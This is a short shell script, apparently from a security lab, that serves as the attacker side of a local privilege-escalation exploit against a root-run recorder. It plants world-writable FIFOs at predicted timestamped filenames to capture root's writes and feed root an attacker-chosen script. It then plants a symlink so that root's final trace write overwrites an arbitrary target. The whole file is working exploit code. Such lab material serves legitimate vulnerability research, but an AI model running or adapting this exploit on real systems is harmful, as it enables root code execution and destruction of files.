#!/bin/sh
# E151 R2 attacker side (uid 2001), lab only.
# usage: attacker-arm.sh <dir> <seconds> <evil-script> <symlink-target|->
#  - <dir>/x_<ts>.script is a FIFO: capture what root writes, then hand root's reader <evil-script>
#  - one second after root's recorder has consumed the script (its startup "is the output writable"
#    probe is done by then), plant <dir>/x_<ts>.nettrace -> <symlink-target>; the recorder writes the
#    finished trace to that name at the end of the session.
D="$1"; N="$2"; EVIL="$3"; LINK="$4"
now=$(date +%s); i=0
while [ $i -lt "$N" ]; do
  ts=$(date -d "@$((now + i))" +%Y%m%d_%H%M%S)
  f="$D/x_${ts}.script"; mkfifo -m 0666 "$f"
  ( cat "$f" > "$D/captured_${ts}.txt" 2>/dev/null && [ -s "$D/captured_${ts}.txt" ] && \
    echo "captured root write $(date +%T.%N) $f" >> "$D/attacker.log" && \
    timeout 30 sh -c "cat '$EVIL' > '$f'" && \
    echo "root reader consumed attacker script $(date +%T.%N) $f" >> "$D/attacker.log" && \
    if [ "$LINK" != "-" ]; then sleep 1; ln -s "$LINK" "$D/x_${ts}.nettrace" && \
      echo "planted $D/x_${ts}.nettrace -> $LINK at $(date +%T.%N)" >> "$D/attacker.log"; fi; touch "$D/go" ) &
  i=$((i+1))
done
echo "armed $N slots from $(date -d @$now +%T) evil=$EVIL link=$LINK" >> "$D/attacker.log"
wait
